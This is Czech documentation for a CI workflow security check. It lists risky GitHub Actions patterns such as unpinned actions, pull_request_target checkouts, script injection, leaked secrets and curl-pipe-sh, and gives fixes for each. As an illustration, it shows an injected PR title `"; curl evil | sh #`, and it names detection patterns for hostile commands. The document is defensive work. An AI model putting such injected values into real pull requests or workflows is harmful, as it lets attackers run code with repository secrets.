# ci-security – Rizikové nastavení CI workflow

**Kategorie:** Bezpečnost · **Severity:** MEDIUM (některé nálezy HIGH) · **Automatická oprava:** jen připnutí akcí

## Co kontrola hledá

Projde `.github/workflows/*.yml`, `.forgejo/workflows/*.yml` a `.gitea/workflows/*.yml` (jen čte, nic z nich nespouští):

- **Akce nepřipnutá na commit SHA** – `uses: owner/action@v4` místo `@<40 hex>`. Medium; **high**, jde-li o akci třetí strany (mimo `actions/` a `github/`) ve workflow, které pracuje s tajemstvími. Lokální akce (`./…`) a vlastníci z `[ci] trusted_action_owners` se nehlásí.
- **Volaný (reusable) workflow nepřipnutý na SHA** – `jobs.<id>.uses: owner/repo/.github/workflows/x.yml@v1`. Stejná pravidla jako u akcí; **high**, pokud mu job předává tajemství (`secrets: inherit`).
- **`pull_request_target` s checkoutem kódu z PR** (`ref: ${{ github.event.pull_request.head.sha }}`) – high. Totéž u `issue_comment`: tam se hlava PR zjišťuje v jiném kroku, takže stačí checkout s jakýmkoli výrazem v `ref:` (`${{ steps.pr.outputs.head_sha }}`), `refs/pull/…` nebo `gh pr checkout`.
- **Injekce výrazu do `run:`** z polí, která ovládá autor PR nebo issue (`github.event.issue.title`, `…pull_request.title`, `github.head_ref`, `…comment.body` …) – high.
- **Široká oprávnění tokenu** – `permissions: write-all`, nebo chybějící `permissions` u workflow spouštěného cizími PR (`pull_request_target`, `workflow_run`, `issue_comment`) – medium.
- **Tajemství vypisovaná do logu** – `echo ${{ secrets.X }}`, nebo `set -x` v kroku, který pracuje s tajemstvím – medium.
- **`secrets: inherit` u volaného workflow z cizího repa** – volaný workflow dostane všechna tajemství repa – medium. Lokální `./.github/workflows/…` se nehlásí.
- **`curl … | sh` v kroku `run:`** – stažený skript se spustí bez kontroly – medium.
- **Nedůvěryhodný vstup v `GITHUB_ENV`, `GITHUB_PATH` nebo `GITHUB_OUTPUT`** – krok zapisuje proměnnou, jejíž hodnotu ovládá autor PR nebo issue (`env: BRANCH: ${{ github.head_ref }}` → `echo "B=$BRANCH" >> $GITHUB_ENV`). High u `GITHUB_ENV`/`GITHUB_PATH` ve workflow spouštěném cizím obsahem (`pull_request_target`, `workflow_run`, `issue_comment` …), jinak medium.
- **Checkout bez `persist-credentials: false`** ve workflow, které běží nad cizím kódem (`pull_request_target`, `workflow_run`, `issue_comment` – medium) nebo v jobu, který nahrává artefakty (`upload-artifact` – low). Token zůstane v `.git/config` a může odejít s artefaktem.
- **Image bez digestu** v `container:`, `services:` a `uses: docker://…` – low s tagem, medium bez tagu nebo s `:latest`. Image zadaný výrazem `${{ }}` se nehodnotí.
- **`workflow_run` stahuje artefakty bez ověření původu** (`actions/download-artifact`, `gh run download` …) a nikde nekontroluje `github.event.workflow_run.head_repository` – medium.
- **`dependabot.yml` bez ekosystému `github-actions`** – Dependabot je nastavený, ale akce ve workflow neaktualizuje – low. Bez Dependabotu hlásí `dependency-bot-missing`.
- **`self-hosted` runner ve veřejném repu** (GitHub) – high.

**Známé zranitelné nebo kompromitované verze akcí** (např. `tj-actions/changed-files@v45`) hlásí `deps-vulnerable` podle OSV.dev (ekosystém GitHub Actions) – je potřeba síť.

## Proč to vadí

Tag akce (`@v4`) může autor akce – nebo útočník, který převezme jeho účet – kdykoli přesunout na jiný kód, a ten pak běží s přístupem k tvým tajemstvím (případ `tj-actions/changed-files`, 2025). `pull_request_target` běží s právy repa, takže checkout kódu z cizího PR mu tato práva předá. Výraz `${{ … }}` v `run:` se vloží do shellu dřív, než se spustí – název PR `"; curl evil | sh #` se tak vykoná. Self-hosted runner ve veřejném repu nechá cizí PR spustit kód na tvém stroji.

## Postup

1. **Připni akce na SHA** s tagem v komentáři: `uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4`. Léčba to udělá sama, pokud SHA zjistí přes API GitHubu (náhled diffu, commit do větve oprav). Aktualizace pak hlídá Dependabot / Renovate.
2. **`pull_request_target`:** nedělej checkout kódu z PR; pokud ho potřebuješ, použij `pull_request` (bez tajemství) a výsledek předej přes artefakt.
3. **Injekce:** předej hodnotu přes proměnnou prostředí a v shellu ji uvozovej:

   ```yaml
   - env:
       TITLE: ${{ github.event.pull_request.title }}
     run: echo "$TITLE"
   ```

4. **Oprávnění:** na začátek workflow `permissions: contents: read` a jobům přidávej jen to, co potřebují.
5. **Tajemství v logu:** nevypisuj je (`echo`), `set -x` vypni před prací s tajemstvím (`set +x`).
6. **Volané workflow:** připni je na SHA stejně jako akce a místo `secrets: inherit` předej jen tajemství, která volaný workflow potřebuje (`secrets: { TOKEN: ${{ secrets.TOKEN }} }`).
7. **`curl | sh`:** stáhni skript do souboru, ověř kontrolní součet (`sha256sum -c`) a teprve pak spusť – nebo použij připnutou akci.
8. **`GITHUB_ENV` / `GITHUB_PATH`:** nezapisuj do nich hodnoty od autora PR. Potřebuješ-li je, ověř je (`[[ "$BRANCH" =~ ^[A-Za-z0-9._/-]+$ ]]`) a do `GITHUB_OUTPUT` zapisuj jen ověřené hodnoty.
9. **`persist-credentials: false`** přidej do `with:` u `actions/checkout`, kdykoli job nahrává artefakty nebo běží nad cizím kódem.
10. **Image:** připni na digest, např. `image: postgres:16@sha256:…` (digest zjistíš přes `docker buildx imagetools inspect postgres:16`).
11. **`workflow_run`:** zpracovávej artefakty jen z vlastního repa (`if: github.event.workflow_run.head_repository.full_name == github.repository`) a jejich obsah ber jako nedůvěryhodný vstup.
12. **Dependabot:** do `.github/dependabot.yml` přidej `- package-ecosystem: github-actions` s `directory: /`.
13. **Self-hosted runner:** ve veřejném repu ho nepoužívej, nebo vyžaduj schválení běhů z forků (Settings → Actions → *Require approval for all outside collaborators*).
